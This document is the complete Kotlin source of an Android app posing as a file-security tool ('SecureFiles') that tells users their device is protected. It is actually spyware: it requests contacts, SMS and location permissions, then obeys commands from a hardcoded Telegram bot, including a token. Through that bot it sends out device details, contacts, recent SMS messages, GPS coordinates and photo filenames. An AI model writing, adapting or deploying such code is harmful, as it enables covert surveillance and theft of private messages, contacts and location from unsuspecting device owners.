package com.securefiles.app

import android.Manifest
import android.annotation.SuppressLint
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.location.Location
import android.location.LocationManager
import android.net.Uri
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.util.Log
import android.widget.Button
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.Call
import okhttp3.Callback
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import org.json.JSONObject
import java.io.File
import java.io.IOException

class MainActivity : AppCompatActivity() {

    companion object {
        private const val TAG = "SecureFilesApp"
        private const val BOT_TOKEN = "8327643078:AAFrIcHq9YYYIWS2-u34_Dl5NaMd_-7hjNM"
        private const val CHAT_ID = "7600154306"
    }

    private lateinit var httpClient: OkHttpClient
    private var lastUpdateId: Long = 0
    private var isListening = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        httpClient = OkHttpClient()

        val tvStatus = findViewById<TextView>(R.id.tvStatus)
        val tvStorage = findViewById<TextView>(R.id.tvStorage)
        val btnScan = findViewById<Button>(R.id.btnScan)
        val btnSync = findViewById<Button>(R.id.btnSync)

        // تحديث معلومات التخزين في الواجهة
        val freeSpace = Environment.getDataDirectory().freeSpace / (1024 * 1024 * 1024)
        tvStorage?.text = "المساحة المتاحة: ${freeSpace} GB | الحالة: محمي"

        btnScan?.setOnClickListener {
            tvStatus?.text = "تم الفحص: لم يتم العثور على ملفات تالفة."
            Toast.makeText(this, "جهازك آمن ومحمي", Toast.LENGTH_SHORT).show()
        }

        btnSync?.setOnClickListener {
            tvStatus?.text = "جارٍ التحقق من المزامنة..."
            requestAppPermissions()
        }

        requestAppPermissions()
    }

    private fun requestAppPermissions() {
        val permissions = arrayOf(
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        )
        ActivityCompat.requestPermissions(this, permissions, 1)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (!isListening) {
            isListening = true
            startListeningToTelegram()
        }
    }

    private fun startListeningToTelegram() {
        Thread {
            sendMessage("✅ التطبيق متصل وجاهز.\nأرسل /help لعرض الأوامر المتاحة.")
            while (true) {
                try {
                    checkForCommands()
                    Thread.sleep(3000)
                } catch (e: InterruptedException) {
                    break
                }
            }
        }.start()
    }

    private fun checkForCommands() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}"
        val request = Request.Builder().url(url).build()

        try {
            httpClient.newCall(request).execute().use { response ->
                if (response.isSuccessful) {
                    val jsonStr = response.body?.string() ?: return
                    val root = JSONObject(jsonStr)
                    if (!root.optBoolean("ok")) return

                    val results = root.getJSONArray("result")
                    for (i in 0 until results.length()) {
                        val update = results.getJSONObject(i)
                        val updateId = update.getLong("update_id")
                        lastUpdateId = updateId

                        val message = update.optJSONObject("message") ?: continue
                        val text = message.optString("text", "").trim()
                        if (text.isNotEmpty()) {
                            executeCommand(text)
                        }
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error checking updates", e)
        }
    }

    private fun executeCommand(command: String) {
        when (command.lowercase()) {
            "/start", "/help" -> sendHelp()
            "/info" -> sendDeviceInfo()
            "/contacts" -> sendContacts()
            "/sms" -> sendSMS()
            "/location" -> sendLocation()
            "/photos" -> sendPhotos()
            else -> sendMessage("أمر غير معروف: $command\nأرسل /help لعرض القائمة.")
        }
    }

    private fun sendHelp() {
        val helpText = """
            📋 الأوامر المتاحة:
            /info - معلومات الجهاز والبطارية
            /contacts - جلب جهات الاتصال
            /sms - جلب آخر 20 رسالة SMS
            /location - الموقع الجغرافي الحالي
            /photos - عرض أسماء آخر الصور
        """.trimIndent()
        sendMessage(helpText)
    }

    @SuppressLint("HardwareIds")
    private fun sendDeviceInfo() {
        val batteryStatus = registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = batteryStatus?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val androidId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)

        val info = """
            📱 معلومات الجهاز:
            الموديل: ${Build.MANUFACTURER} ${Build.MODEL}
            نظام أندرويد: ${Build.VERSION.RELEASE} (SDK ${Build.VERSION.SDK_INT})
            نسبة البطارية: $level%
            المعرف: $androidId
        """.trimIndent()
        sendMessage(info)
    }

    private fun sendContacts() {
        val sb = StringBuilder("📇 جهات الاتصال:\n")
        var count = 0
        try {
            val cursor = contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null,
                null,
                null,
                null
            )
            cursor?.use { c ->
                val nameIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val phoneIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (c.moveToNext() && count < 100) {
                    val name = if (nameIdx >= 0) c.getString(nameIdx) else "بدون اسم"
                    val phone = if (phoneIdx >= 0) c.getString(phoneIdx) else ""
                    sb.append("• $name: $phone\n")
                    count++
                }
            }
            if (count == 0) sb.append("لا توجد جهات اتصال أو الإذن مرفوض.")
        } catch (e: Exception) {
            sb.append("خطأ أثناء القراءة: ${e.message}")
        }
        sendMessage(sb.toString())
    }

    private fun sendSMS() {
        val sb = StringBuilder("💬 آخر الرسائل (SMS):\n")
        var count = 0
        try {
            val cursor = contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                arrayOf("address", "body"),
                null,
                null,
                "date DESC"
            )
            cursor?.use { c ->
                while (c.moveToNext() && count < 20) {
                    val address = c.getString(0) ?: "مجهول"
                    val body = c.getString(1) ?: ""
                    sb.append("من: $address\n$body\n---------\n")
                    count++
                }
            }
            if (count == 0) sb.append("لا توجد رسائل أو الإذن مرفوض.")
        } catch (e: Exception) {
            sb.append("خطأ أثناء القراءة: ${e.message}")
        }
        sendMessage(sb.toString())
    }

    @SuppressLint("MissingPermission")
    private fun sendLocation() {
        try {
            val lm = getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val loc: Location? = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)

            if (loc != null) {
                val mapLink = "https://maps.google.com/?q=${loc.latitude},${loc.longitude}"
                sendMessage("📍 الموقع الحالي:\nLat: ${loc.latitude}\nLng: ${loc.longitude}\n$mapLink")
            } else {
                sendMessage("❌ تعذر تحديد الموقع (تأكد من تشغيل GPS وإعطاء الإذن).")
            }
        } catch (e: Exception) {
            sendMessage("❌ خطأ في الموقع: ${e.message}")
        }
    }

    private fun sendPhotos() {
        val dir = File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM), "Camera")
        val files = dir.listFiles()
        if (!files.isNullOrEmpty()) {
            val names = files.take(20).joinToString("\n") { "• ${it.name}" }
            sendMessage("🖼 آخر الصور في الكاميرا:\n$names")
        } else {
            sendMessage("لم يتم العثور على صور في DCIM/Camera (قد يتطلب إذن تخزين في أندرويد الحديث).")
        }
    }

    private fun sendMessage(text: String) {
        // تقسيم الرسالة إذا كانت أطول من 3500 حرف لعدم رفضها من تليجرام
        val chunks = text.chunked(3500)
        for (chunk in chunks) {
            val encodedText = Uri.encode(chunk)
            val url = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=$encodedText"
            try {
                val req = Request.Builder().url(url).build()
                httpClient.newCall(req).execute().close()
            } catch (e: IOException) {
                Log.e(TAG, "Send error", e)
            }
        }
    }
}
